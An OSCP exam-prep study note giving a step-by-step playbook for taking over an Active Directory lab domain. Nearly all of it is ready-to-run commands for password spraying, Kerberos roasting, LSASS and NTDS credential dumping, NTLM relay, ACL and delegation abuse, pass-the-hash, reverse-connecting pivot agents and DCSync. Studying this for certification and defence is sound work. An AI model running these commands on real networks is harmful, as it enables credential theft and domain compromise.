---
tags:
  - oscp
  - active-directory
  - methodology
  - playbook
  - pivoting
aliases:
  - OSCP AD Set
  - AD Set Playbook
  - AD Exam Playbook
  - AD Attack Playbook
created: 2026-12-06
---

# OSCP AD Set — Full Attack Playbook

> [!abstract] What this note is
> The **end-to-end playbook for the OSCP Active Directory set** — not just individual attacks, but the *order of operations*: where to start, how to enumerate, which attacks to try in what sequence, how to move laterally, how to **pivot** to hosts you can't reach directly, and how to drive it all with BloodHound. The deep-dives live in the linked notes; this is the **conductor** that tells you what to do first, second, third.
> Companions: [[AD Enumeration Methodology]] (the recon engine), [[BloodHound - First Timers Guide]] (the mapping tool), [[Active Directory Playbook]] (raw command reference), [[Kerberos Authentication]] (roasting theory), [[AD Objects, Groups and Trusts]] (ACL edges), [[Shells, Transfers and Commands Cheatsheet]] (exec + transfer).

---

## 1. The exam AD set — what you're walking into

> [!important] The shape of it
> - The AD set is **3 machines** (typically 1 DC + 2 domain-joined hosts) worth **40 points**, scored as a **chain** — you generally need to walk through the hosts to the DC.
> - It is **assumed breach**: you are **given an initial credential** (a standard domain user, sometimes with a starting foothold on one box). You do **not** have to earn the first foothold like the standalone boxes.
> - So your job starts at *"I have one low-priv credential — now what?"* That's where this playbook begins.

> [!tip] Mindset: it's a credential-gathering loop, not a sequence of exploits
> AD rarely falls to a CVE. It falls to **a chain of credentials and permissions**: user A's creds → a share → user B's hash → a host B admin → LSASS → user C → DCSync. Your whole game is **enumerate → grab a credential → re-enumerate with it → repeat** until you hit Domain Admin. Memorize the loop in §2; everything else is detail.

---

## 2. The master loop (tattoo this on your brain)

> [!important] enumerate -> attack -> collect credential -> RE-ENUMERATE -> pivot -> repeat
> 1. **Enumerate** everything the current identity can see (§4).
> 2. **Attack** the surface it exposes — roast, spray, loot, abuse an ACL (§6).
> 3. **Collect** whatever credential/hash/shell that yields.
> 4. **Re-enumerate** as the new identity — *the map redraws every time your identity changes.* **This is the step beginners skip.**
> 5. **Sweep** the new credential against every host (local-admin check).
> 6. **Pivot** if the next target isn't directly reachable (§7).
> 7. Repeat until DCSync / Domain Admin (§8).

> [!warning] The #1 failure mode
> Enumerating **once** with the given creds and never again. Every new credential re-opens doors the previous identity couldn't see. After *every* cred: re-run shares, re-run BloodHound, re-sweep hosts.

---

## 3. Phase 0 — Map the network and the hosts

> [!note] Find every host and identify the DC
> ```bash
> :: Sweep the subnet you were given (adjust range to the exam's)
> nmap -p- --min-rate 2000 10.10.x.0/24 -oN hosts-allports.txt
>
> :: Identify the DC by its fingerprint: 88 (Kerberos) + 389/3268 (LDAP/GC)
> nmap -p 53,88,135,139,389,445,464,636,3268,5985,3389 10.10.x.0/24 --open
> ```
> Build two living files you will reuse constantly:
> ```bash
> :: Every AD host IP goes here (feeds the sweep)
> echo -e "10.10.x.10\n10.10.x.11\n10.10.x.12" > targets.txt
>
> :: Every username discovered goes here (feeds roasting + spraying)
> :: start empty, fill as you enumerate
> touch users.txt
> ```

> [!important] Names, not IPs — put the whole domain in /etc/hosts
> Kerberos breaks on raw IPs. The moment you know the DC/host names:
> ```bash
> :: Map DC + any member hosts; use the FQDN and short names
> :: 10.10.x.10  corp.local DC01.corp.local DC01
> :: 10.10.x.11  MS01.corp.local MS01
> sudo vim /etc/hosts
> ```

> [!tip] Reachability note (this is where pivoting may come in)
> On most exam sets all three hosts are **directly reachable** from the VPN. But if a box is **dual-homed** (two NICs) or sits on an **internal subnet** you can't ping from Kali, you'll compromise the reachable host first and **pivot through it** to reach the rest — see §7. Always check: after you shell a box, look at its `ipconfig /all` / `ip a` for a **second network** you couldn't see before.

---

## 4. Phase 1 — Enumerate from the assumed-breach credential

> [!abstract] Full method is in [[AD Enumeration Methodology]] — this is the exam-speed version
> Run these in order the moment your given creds work. Each result feeds the next.

> [!example] The credentialed enumeration sprint
> ```bash
> :: 0. Validate the given cred and read the lockout policy BEFORE spraying
> nxc smb $DC -u $USER -p "$PASS"
>
> nxc smb $DC -u $USER -p "$PASS" --pass-pol
>
> :: 1. Pull users (-> users.txt) and read descriptions for plaintext passwords
> nxc smb $DC -u $USER -p "$PASS" --users
>
> :: 2. Groups — note members of Domain Admins / Account Operators / Backup Operators
> nxc ldap $DC -u $USER -p "$PASS" --groups
>
> :: 3. Shares — read SYSVOL (GPP cpassword) + every custom share
> nxc smb $DC -u $USER -p "$PASS" --shares
>
> :: 4. The sweep — is this cred local admin ANYWHERE? watch for (Pwn3d!)
> nxc smb targets.txt -u $USER -p "$PASS" --continue-on-success
> ```

> [!todo] What each result tells you to do next
> - **Password in a description** -> you have a new cred -> re-enumerate as them.
> - **Readable custom share** -> loot it (ntds backup? config? creds?).
> - **(Pwn3d!) on a host** -> shell in, dump LSASS/SAM (§6.5), harvest more creds.
> - **Privileged group member spotted** -> that account is your target; check BloodHound for a path to it.

---

## 5. Phase 2 — BloodHound (map the permission paths)

> [!abstract] Full walkthrough in [[BloodHound - First Timers Guide]]
> Run this the instant any credential works — it draws the route to DA for you.

> [!example] Collect + load
> ```bash
> :: Collect the whole graph (use CE collector for BloodHound CE)
> bloodhound-ce-python -u $USER -p "$PASS" -d $DOMAIN -ns $DC -c all --zip
>
> :: With a hash instead of a password (leading : = empty LM)
> bloodhound-ce-python -u $USER --hashes :$NTHASH -d $DOMAIN -ns $DC -c all --zip
> ```
> Then: `http://localhost:8080` -> **Administration -> File Ingest** -> drag the zip.

> [!important] The three clicks that matter
> 1. Search your user -> **Mark as Owned**.
> 2. Pathfinding: **Start = your user, End = Domain Admins**.
> 3. Click each **edge** on the path -> **Abuse Info -> Linux Abuse** (you're on Kali) -> copy the commands.

> [!tip] The queries to run every time
> Shortest Paths from Owned -> Shortest Paths to Domain Admins -> Kerberoastable -> AS-REP Roastable -> Principals with DCSync Rights. Each new cred -> mark Owned -> re-path (the route usually shortens).

---

## 6. Phase 3 — The attack catalog (pick based on what enum revealed)

### 6.1 Password spraying

> [!example] Spray one password across all users (mind lockout from §4.0)
> ```bash
> :: Reuse a found/guessed password across every user; (Pwn3d!) = local admin
> nxc smb $DC -u users.txt -p 'Found_Password1' --continue-on-success
>
> :: Season-based guesses when you have nothing (ONLY if lockout threshold = None)
> nxc smb $DC -u users.txt -p 'Autumn2024!' --continue-on-success
> ```

### 6.2 Kerbrute — user enumeration & spraying (no creds needed)

> [!example] Validate/discover usernames even before you have a password
> ```bash
> :: User existence — valid users return a different Kerberos error
> kerbrute userenum -d $DOMAIN --dc $DC /usr/share/seclists/Usernames/xato-net-10-million-usernames-dup.txt
>
> :: Kerbrute can also spray a password across a userlist
> kerbrute passwordspray -d $DOMAIN --dc $DC users.txt 'Password123!'
> ```

### 6.3 AS-REP Roasting (users with pre-auth disabled)

> [!example] Needs only a username list — great early win
> ```bash
> :: Find + grab AS-REP hashes for pre-auth-disabled accounts
> impacket-GetNPUsers $DOMAIN/ -dc-ip $DC -usersfile users.txt -no-pass -format hashcat -outputfile asrep.hash
>
> :: Crack (hashcat mode 18200)
> hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
> ```

### 6.4 Kerberoasting (service accounts with SPNs)

> [!example] Needs a valid domain credential
> ```bash
> :: Request TGS for every SPN account and dump crackable hashes
> impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $DC -request -outputfile kerb.hash
>
> :: Crack (hashcat mode 13100)
> hashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt
> ```
> See [[Kerberos Authentication]] for why this works (TGS encrypted with the service account's NT hash).

### 6.5 Credential looting (shares, GPP, SAM, LSASS, NTDS)

> [!example] Where cleartext/hashes hide
> ```bash
> :: GPP cpassword in SYSVOL -> instant decrypt (AES key is public)
> nxc smb $DC -u $USER -p "$PASS" -M gpp_password
> gpp-decrypt <cpassword-string>
>
> :: On a host you're admin on: dump SAM (local) + LSA (cached domain creds)
> nxc smb $TARGET -u $USER -p "$PASS" --sam --lsa
>
> :: Dump LSASS memory for cleartext + hashes + tickets of logged-on users
> nxc smb $TARGET -u $USER -p "$PASS" -M lsassy
>
> :: Found an ntds.dit + SYSTEM backup? decrypt offline (every domain hash)
> impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
> ```
> Hash-type reminder: **NT hash = pass-the-hash**; `$DCC2$` cached creds, roast hashes, NetNTLM = **crack only**.

### 6.6 NTLM Relay (situational on the exam)

> [!warning] Only works when SMB signing is NOT required
> ```bash
> :: Check signing first — signing:True on the DC means relay to it is dead
> nxc smb targets.txt --gen-relay-list relay-targets.txt
>
> :: Poison + relay (capture auth, replay it to a host that doesn't require signing)
> sudo responder -I tun0
> impacket-ntlmrelayx -tf relay-targets.txt -smb2support -c 'whoami'
> ```
> On OSCP, relay is **rarely the intended path** (and most DCs require signing), but know it. Captured **NetNTLMv2** hashes (mode 5600) can also just be cracked.

### 6.7 ACL abuse (the BloodHound edges)

> [!example] Turn a permission edge into a credential — abuse per edge
> ```bash
> :: ForceChangePassword — reset a target user's password
> net rpc password "targetuser" "NewPass123!" -U "$DOMAIN"/"$USER"%"$PASS" -S $DC
>
> :: GenericAll / GenericWrite over a USER -> targeted Kerberoast (set a fake SPN, roast, remove)
> targetedKerberoast.py -d $DOMAIN -u $USER -p "$PASS"
>
> :: GenericAll / GenericWrite over a COMPUTER -> RBCD (see §6.8) or Shadow Credentials:
> certipy shadow auto -u $USER@$DOMAIN -p "$PASS" -account 'TARGETCOMPUTER$'
>
> :: AddMember over a group -> add yourself
> net rpc group addmem "Target Group" "$USER" -U "$DOMAIN"/"$USER"%"$PASS" -S $DC
> ```
> Edge meanings are in [[AD Objects, Groups and Trusts]] §4. Always confirm the exact command from BloodHound's **Abuse Info -> Linux Abuse** — it fills in the names for you.

### 6.8 Resource-Based Constrained Delegation (RBCD)

> [!example] When you have GenericAll/GenericWrite over a computer object
> ```bash
> :: 1. Add a fake computer you control (needs MachineAccountQuota > 0; SAMR avoids LDAPS issues)
> impacket-addcomputer -method SAMR -computer-name 'FAKE01$' -computer-pass 'FakePass123!' -dc-ip $DC "$DOMAIN/$USER" -hashes :$NTHASH
>
> :: 2. Configure the target to allow FAKE01$ to delegate to it
> impacket-rbcd -delegate-from 'FAKE01$' -delegate-to 'TARGET$' -action 'write' "$DOMAIN/$USER" -hashes :$NTHASH
>
> :: 3. Get a service ticket impersonating Administrator for the target
> impacket-getST -spn 'cifs/target.corp.local' -impersonate 'Administrator' "$DOMAIN/FAKE01$:FakePass123!"
>
> :: 4. Use the ticket
> export KRB5CCNAME='Administrator@cifs_target.corp.local@CORP.LOCAL.ccache'
> impacket-secretsdump -k -no-pass target.corp.local
> ```

---

## 7. Phase 4 — Lateral movement & pivoting

### 7.1 Remote execution (once you hold a working credential)

> [!example] Ways to run commands / get a shell on a host
> ```bash
> :: WinRM shell (password or pass-the-hash)
> evil-winrm -i $TARGET -u $USER -p "$PASS"
> evil-winrm -i $TARGET -u $USER -H $NTHASH
>
> :: Impacket exec methods (semi-interactive SYSTEM) — try in this order
> impacket-psexec $DOMAIN/$USER:"$PASS"@$TARGET
> impacket-wmiexec $DOMAIN/$USER:"$PASS"@$TARGET
> impacket-smbexec $DOMAIN/$USER:"$PASS"@$TARGET
> impacket-atexec $DOMAIN/$USER:"$PASS"@$TARGET "whoami"
>
> :: RDP with a password or pass-the-hash
> xfreerdp /u:$USER /p:"$PASS" /v:$TARGET /cert:ignore
> xfreerdp /u:$USER /pth:$NTHASH /v:$TARGET /cert:ignore
> ```

### 7.2 Passing credentials (hash / ticket / key)

> [!example] Reuse creds without the plaintext
> ```bash
> :: Pass-the-Hash — NT hash straight into any impacket tool / nxc / evil-winrm
> impacket-wmiexec -hashes :$NTHASH $DOMAIN/$USER@$TARGET
>
> :: Overpass-the-Hash — turn an NT hash into a Kerberos TGT
> impacket-getTGT $DOMAIN/$USER -hashes :$NTHASH
> export KRB5CCNAME=$USER.ccache
> impacket-wmiexec -k -no-pass $DOMAIN/$USER@target.corp.local
>
> :: Pass-the-Ticket — use a .ccache / .kirbi you obtained
> export KRB5CCNAME=ticket.ccache
> impacket-psexec -k -no-pass $DOMAIN/$USER@target.corp.local
> ```

### 7.3 The sweep — the engine of lateral movement

> [!important] Re-run after EVERY new credential
> ```bash
> :: Throw every credential you own at every host; (Pwn3d!) = you own that box
> nxc smb targets.txt -u $USER -p "$PASS" --continue-on-success
> nxc smb targets.txt -u $USER -H $NTHASH --continue-on-success
> ```

### 7.4 Pivoting / tunneling (when a host isn't directly reachable)

> [!warning] The scenario
> You shell **MS01**, run `ipconfig /all`, and see it has a **second NIC** on `172.16.x.0/24` where the DC lives — a network your Kali can't reach. You must **tunnel through MS01** to attack the DC. This is the piece the other notes didn't cover.

> [!example] Option A — Ligolo-ng (cleanest, preferred)
> ```bash
> :: ON KALI: set up the tun interface + start the proxy listener
> sudo ip tuntap add user $(whoami) mode tun ligolo
> sudo ip link set ligolo up
> ./proxy -selfcert
>
> :: ON THE COMPROMISED HOST (MS01): run the agent back to Kali
> .\agent.exe -connect KALI_IP:11601 -ignore-cert
>
> :: BACK ON KALI in the ligolo console: pick the session, then add a route to the internal net
> session
> :: (select the agent)
> :: then on Kali, route the internal subnet through ligolo:
> sudo ip route add 172.16.x.0/24 dev ligolo
> ```
> Now Kali tools hit `172.16.x.0/24` **directly** — nmap, nxc, evil-winrm, impacket all just work against the internal DC.

> [!example] Option B — Chisel + proxychains (classic)
> ```bash
> :: ON KALI: start chisel server (reverse SOCKS)
> ./chisel server -p 8000 --reverse
>
> :: ON MS01: connect back, expose a SOCKS5 proxy on the server
> .\chisel.exe client KALI_IP:8000 R:socks
>
> :: ON KALI: point proxychains at 127.0.0.1:1080 (socks5), then prefix tools
> :: /etc/proxychains4.conf -> "socks5 127.0.0.1 1080"
> proxychains nxc smb 172.16.x.10
> proxychains impacket-secretsdump $DOMAIN/$USER:"$PASS"@172.16.x.10
> ```

> [!example] Option C — sshuttle (if you have SSH creds on a Linux pivot)
> ```bash
> :: Route the internal subnet over an SSH session — transparent, no proxychains
> sshuttle -r user@PIVOT_IP 172.16.x.0/24
> ```

> [!tip] Port-forward a single service (when you only need one port)
> ```bash
> :: SSH local forward: reach internal DC's SMB on your localhost:445
> ssh -L 445:172.16.x.10:445 user@PIVOT_IP
> ```

---

## 8. Phase 5 — Endgame (own the domain)

> [!example] DCSync — dump every hash once you're DA-equivalent
> ```bash
> :: Remote DCSync (needs DA or Replicating Directory Changes rights)
> impacket-secretsdump -just-dc $DOMAIN/$USER:"$PASS"@$DC
>
> :: NT hashes only (cleaner), or target one account
> impacket-secretsdump -just-dc-ntlm $DOMAIN/$USER:"$PASS"@$DC
> impacket-secretsdump -just-dc-user krbtgt $DOMAIN/$USER:"$PASS"@$DC
> ```

> [!success] You're done when
> You have the **Administrator NT hash** (or DA creds) and can PtH into the DC:
> ```bash
> evil-winrm -i $DC -u Administrator -H $ADMIN_NTHASH
> ```
> Grab all three `proof.txt` / `local.txt` flags across the set.

> [!note] Persistence (nice-to-have, rarely required for points)
> The **krbtgt** hash forges Golden Tickets; a host machine-account hash forges Silver Tickets. Document them; you usually don't need them for the flags.

---

## 9. Exam-day order of operations (the compressed checklist)

> [!todo] Run top to bottom, loop on every new credential
> - [ ] nmap the subnet; identify the DC; names into `/etc/hosts`; build `targets.txt`.
> - [ ] Validate given creds; read **lockout policy**.
> - [ ] `--users` (-> users.txt, read descriptions), `--groups`, `--shares`.
> - [ ] **Sweep** given cred vs all hosts (`--continue-on-success`).
> - [ ] **BloodHound**: collect, mark Owned, path to Domain Admins.
> - [ ] **AS-REP roast** + **Kerberoast** -> crack offline.
> - [ ] Loot: GPP, SYSVOL, custom shares; on any admin host dump **SAM/LSA/LSASS**.
> - [ ] Walk any BloodHound ACL edge (Abuse Info -> Linux Abuse).
> - [ ] On each new cred/hash: **re-sweep + re-run BloodHound**.
> - [ ] Shell a host with a second NIC? **pivot** (ligolo/chisel) and repeat on the internal net.
> - [ ] DA-equivalent -> **DCSync** -> PtH the DC -> collect all flags.

---

## 10. Gotchas that waste exam time

> [!failure] Common traps
> - **Using IPs with Kerberos** -> clock-skew / name errors. Always `/etc/hosts` + FQDN. Sync time: `sudo ntpdate $DC` or `sudo rdate -n $DC`.
> - **Stale backup hashes** -> an ntds/SAM backup's Administrator hash may no longer work (password changed since). Test it; try the *other* accounts' hashes too.
> - **Spraying into a lockout policy** -> always check `--pass-pol` first. Threshold = None means spray freely.
> - **Forgetting to re-enumerate** after a new cred -> you miss the next step entirely.
> - **LDAPS errors on addcomputer** -> switch `-method SAMR`.
> - **Relay failing** -> SMB signing required (signing:True). It's not the path; move on.
> - **Not checking for a second NIC** -> you can't find the 3rd host because it's on an internal subnet; `ipconfig /all` on every shell.

---

### Related notes
- [[AD Enumeration Methodology]]
- [[BloodHound - First Timers Guide]]
- [[Active Directory Playbook]]
- [[Kerberos Authentication]]
- [[AD Objects, Groups and Trusts]]
- [[AD Concepts and Attack Flow]]
- [[Shells, Transfers and Commands Cheatsheet]]
- [[NTLM Authentication]]
